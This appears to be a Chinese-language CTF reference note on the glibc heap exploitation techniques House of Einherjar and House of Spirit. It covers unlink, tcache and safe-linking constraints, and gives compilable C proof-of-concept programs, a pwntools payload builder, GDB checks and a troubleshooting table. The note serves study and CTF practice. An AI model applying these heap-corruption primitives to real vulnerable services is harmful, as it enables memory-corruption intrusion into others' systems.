---
id: glibc-house-of-einherjar-and-spirit
title: "House of Einherjar 与 House of Spirit：伪造 chunk 边界和 unlink 约束"
category: 02-Pwn
subcategory: heap
summary: "用差一空字节触发后向合并或伪造可 free chunk；核对 unlink、tcache 与 nextsize 约束。"
glibc_versions: [">=2.26", "<=2.39"]
arch: [amd64]
platform: [linux]
primitives: [off-by-one-null, arbitrary-free, heap-leak]
provides: [overlapping-chunks, arbitrary-alloc, tcache-poisoning]
mitigations_bypass: [safe-linking, tcache-key]
reliability: medium
verified_on: []
tags: [glibc-2.35, glibc-2.39, house-of-einherjar, house-of-spirit, off-by-one, unlink, PREV_INUSE, tcache, fastbin, nextsize, safe-linking]
sources:
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/house_of_einherjar.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/house_of_spirit.c"
  - "D:/MyMarkdown/CTF-Resources/how2heap/glibc_2.35/tcache_house_of_spirit.c"
  - "D:/MyMarkdown/CTF-Resources/ctf-wiki/docs/zh/docs/pwn/linux/user-mode/heap/ptmalloc2/house-of-einherjar.md"
  - "D:/MyMarkdown/CTF-Resources/hacktricks/src/binary-exploitation/libc-heap/heap-memory-functions/unlink.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

| 维度 | House of Einherjar | House of Spirit |
|---|---|---|
| 原始漏洞 | 偏移 1 的 `NUL` 清除下一 chunk 的 `PREV_INUSE`，并可写其 `prev_size` | 能把一个受控伪指针传给 `free()`，或覆盖待 free 指针 |
| 伪造位置 | 已知地址的堆/栈/BSS；需构造 fake chunk | 已知且可写的堆/栈/BSS；fake user 指针按 0x10 对齐 |
| 关键硬约束 | `size(P) == prev_size(P+size)`、`fd->bk == P`、`bk->fd == P` | `size` 必须等于向上取整后的 chunk 大小；对齐；`IS_MMAPPED/NON_MAIN_ARENA` 清零 |
| 现代 tcache | 必须先把目标大小 tcache 填满 7 个，否则 `free` 只入 tcache，不发生合并 | 未填满时直接进 tcache，**不会检查下一个 chunk 的大小**；填满后才进 fastbin 并检查 next chunk |
| 直接产物 | 一个覆盖存活对象的空闲 chunk，随后做重叠/tcache 投毒 | 下一次（或 `calloc`）分配返回伪地址 |
| 版本要点 | 2.29+ 增加 tcache key；2.32+ safe-linking；2.30+ `unlink_chunk` 的 size/nextsize 检查必须满足 | tcache 路径同样受 2.32 safe-linking/2.29 key 影响；fastbin 大小上限默认 `global_max_fast=0x80` |

**Einherjar 边界计算（x86_64）**

- `c` 为用户指针，chunk 头为 `c-0x10`，`c->prev_size` 在 `c-0x10`，`c->size` 在 `c-0x8`。
- `b` 的 `malloc_usable_size(b)` 正好是 0x28 时，`b[0x28]=0` 清掉 `c->size` 最低字节；`*(size_t *)(b+0x20)=fake_size` 写入 `c->prev_size`。
- fake chunk 地址 `P` 处放置：`P+0=prev_size`、`P+8=size`、`P+0x10=fd=P`、`P+0x18=bk=P`；若 `size >= 0x400` 且 `fd_nextsize != NULL`，还必须让 `fd_nextsize/bk_nextsize` 分别反向指回 `P`。
- 令 `fake_size = (c-0x10) - P`，则 `next_chunk(P) = P+fake_size = c-0x10`，其 `prev_size` 必须等于 `fake_size`，这样才通过 `chunksize(P) == prev_size(next_chunk(P))`。
- 选择 `c` 的 chunk size 最低字节为 `0x01`（如 `0x101`），清零后只剩 `PREV_INUSE` 被清除，实际大小仍为 `0x100`；否则会同时改小 chunk 大小。

**`unlink_chunk` 的三类检查**

| 检查 | 代码语义 | 绕过/满足方式 |
|---|---|---|
| size | `chunksize(P) != prev_size(next_chunk(P))` → abort | fake 头 `size` 与 `P+size` 处的 `prev_size` 写成同一值 |
| 双向链 | `fd->bk == P && bk->fd == P` | 最省事：`fd=bk=P` 自指；或使用可控的 unsafe-unlink 目标 |
| large nextsize | `!in_smallbin_range && fd_nextsize != NULL` 时检查双向 | 小 chunk 跳过；大 chunk 置 `fd_nextsize=bk_nextsize=P` 或保证 `fd_nextsize=NULL`（会跳过 large 分支） |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

**Einherjar 触发链**：`free(c)` → 读取 `c->size & PREV_INUSE` → 为 0 则 `p = c - prev_size(c)` → `unlink_chunk(P)` → 合并 `P` 与 `c` → 结果进入 unsorted。若 tcache 未满，`free(c)` 在进入 consolidation 之前就走了 `tcache_put`，整个链停在缓存层；这是 2.26+ 最常踩的坑。

- 需要至少一个 heap 地址泄露来求 `fake_size`；如果只有 libc 泄露，无法把 fake chunk 放在已知堆位置。
- b 与 c 之间不能有别的分配，且 b 的 usable size 必须使单字节溢出恰好落在 c 的 `size` LSB；用 `malloc_usable_size()` 实测，不要硬猜 0x28。
- 现代 glibc 的 fake chunk 不要依赖“size 字段随便填”；合并后它会被放入 unsorted，随后 `malloc` 还可能检查 `chunksize`、`next` 的 `prev_inuse` 和 `prev_size`。fake 大小与后向边界必须自洽。
- 释放 c 之前要填满对应 tcache（7 个同 size chunk）；若 c 的 size 是 0x100，则用 7 个 `free` 的 0xf8 请求填满索引。
- 形成重叠后，再用 safe-linking 规则投毒：`encoded = target ^ (fd_storage_addr >> 12)`；注意 XOR 的地址是 **存放 next 的地址**，不是 chunk 基址。

**House of Spirit 触发链**：`free(user)` → `_int_free` 检查对齐与 size 合法性 → 未满 tcache 时 `tcache_put` 直接返回（不验证 next chunk）；已满时验证下一个 chunk 的 size 在 `(0x10, av->system_mem)`，随后进入 fastbin。`malloc` 取 tcache，`calloc` 在该区间可绕过 tcache 直接取 fastbin。

- user 指针 `T` 必须 16 字节对齐；chunk 头 `P=T-0x10`，`P+8` 写入 `size`（如 0x40）；`size & 0x7 == 0` 且 `size >= 0x20`。
- 如果走 fastbin（tcache 已满 7 个），还需在 `P+size+8` 放 `nextsize`，典型为 `0x1234`：必须 `>0x10` 且 `<av->system_mem`，且该地址可读。tcache 路径不需要这个 next chunk。
- `IS_MMAPPED(0x2)`、`NON_MAIN_ARENA(0x4)` 必须为 0；`PREV_INUSE` 位在 fastbin size 校验中被忽略，但 size 的其余位必须正确。
- 如果目标是 `__free_hook` 等 libc 地址，先确认 Fake chunk 覆盖的 0x40~0x100 字节内没有会被 `tcache_put` 的 key 写、fastbin 的 fd 写破坏的关键字段；tcache 路径会在 `T+8` 写 key。
- 2.39 的 `calloc` 仍不消费 tcache（2.41 起改为共享 tcache）；想立即拿到 fastbin 伪块，优先 `calloc(1,size)`，或连续 `malloc` 8 次抽干 tcache。

## 可直接改参的 Payload / 代码片段 / 命令（完整可改参的 C/Python/pwntools/Frida/GDB/HTTP 片段）

**Einherjar：差一空字节 + 自指 fake chunk（可编译骨架）**

```c
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <malloc.h>

int main(void) {
    setbuf(stdout, NULL);
    uintptr_t *a = malloc(0x38);          /* fake chunk 放在 a 的数据区 */
    uint8_t  *b = malloc(0x28);
    uint8_t  *c = malloc(0xf8);
    size_t real = malloc_usable_size(b);

    size_t fake_size = (size_t)((c - 0x10) - (uint8_t *)a);
    *(size_t *)(a + 0) = 0;               /* fake prev_size */
    *(size_t *)(a + 1) = fake_size;        /* fake size */
    *(size_t *)(a + 2) = (size_t)a;        /* fd = self */
    *(size_t *)(a + 3) = (size_t)a;        /* bk = self */

    *(size_t *)(b + real - 8) = fake_size; /* c->prev_size */
    b[real] = 0;                           /* off-by-one: c->size &= ~1 */

    for (int i = 0; i < 7; i++) free(malloc(0xf8)); /* 填满 c 的 tcache */
    free(c);                                /* backward consolidation + unlink */
    void *overlap = malloc(0x158);          /* 从 fake chunk 开始分配 */
    printf("overlap=%p fake=%p\n", overlap, (void *)a);
}
```

**House of Spirit：tcache 捷径与 fastbin 双 chunk 边界**

```c
#include <stdlib.h>
#include <stdint.h>
#include <stdio.h>

int main(void) {
    malloc(1);                               /* 初始化 tcache */
    long fake[10] __attribute__((aligned(0x10)));
    fake[1] = 0x40;                          /* fake chunk size（P+8） */
    void *victim = &fake[2];                 /* P = victim-0x10 */
    free(victim);                            /* 2.26+ 未满 tcache：无需 next chunk */
    void *got = malloc(0x30);                /* 返回 victim */

    /* fastbin 版本：先把 0x40 的 tcache 填满 7 个 */
    void *fill[7]; for (int i = 0; i < 7; i++) { fill[i] = malloc(0x30); free(fill[i]); }
    long box[10] __attribute__((aligned(0x10)));
    box[1] = 0x40;                           /* fake chunk size */
    box[9] = 0x1234;                         /* P+0x40 处 next->size，须 >0x10 */
    free(&box[2]);                           /* 进入 fastbin，校验 next size */
    void *got2 = calloc(1, 0x30);            /* 2.26–2.40：绕过 tcache 取回伪块 */
    printf("%p %p\n", got, got2);
}
```

**pwntools 参数化计算（服务端包装函数 `add/free` 自行替换）**

```python
from pwn import p64

# Einherjar：以 P=heap+off 为 fake chunk，victim 为 c 的用户指针
P, c = heap_base + FAKE_OFF, heap_base + VICTIM_OFF
fake_size = (c - 0x10) - P
payload = p64(0) + p64(fake_size) + p64(P) + p64(P)
# 之后用 UAF 把 payload 写到 P，并把 p64(fake_size) 放到 c-0x10

# safe-linking：fd 写在 addr_fd 这个存储位置
addr_fd = heap_base + FD_OFF
encoded = target ^ (addr_fd >> 12)
```

**GDB 观察点**

```gdb
p/x *(size_t *)(c - 8)          # 清零前后 c->size
p/x *(size_t *)(c - 0x10)       # c->prev_size 必须等于 fake_size
b unlink_chunk
x/8gx P
# 单步核对 fd->bk 与 bk->fd 是否都等于 P
```

## 失败模式与排障（列出最常见的 3~5 种翻车原因与直接修法）

| 失败模式 | 症状 | 直接修法 |
|---|---|---|
| tcache 没填满 | `free(c)` 后没有重叠，fake 头仍在，分配行为正常 | 对 c 的 size 先 free 满 7 个同尺寸块；确认 `counts[idx] == 7`，再触发 c |
| fake_size 算错或前向边界没写 | `corrupted size vs. prev_size` / 合成后下一 chunk 检查失败 | 用 `c-0x10` 和 `P` 的运行时地址重算；在 `P+fake_size` 的 `prev_size` 处写同一个值 |
| fake fd/bk 不是自指 | `corrupted double-linked list` | 小 chunk 设 fd=bk=P；大 chunk 额外让 `fd_nextsize=bk_nextsize=P`，或明确置 NULL 走跳过分支 |
| c 的 size 被改成别的值 | 合并后大小异常、next 指针错位 | 选 c 的 size 低字节为 0x01 的尺寸；确认 off-by-one 只落到 size LSB 而非 prev_size/用户数据 |
| Spirit 的 next chunk 不存在 | `free(): invalid next size (fast)` | 要么未满 tcache 直接使用缓存路径，要么在 `P+size+8` 放 `0x1234` 等价合法大小并保证该页可读 |
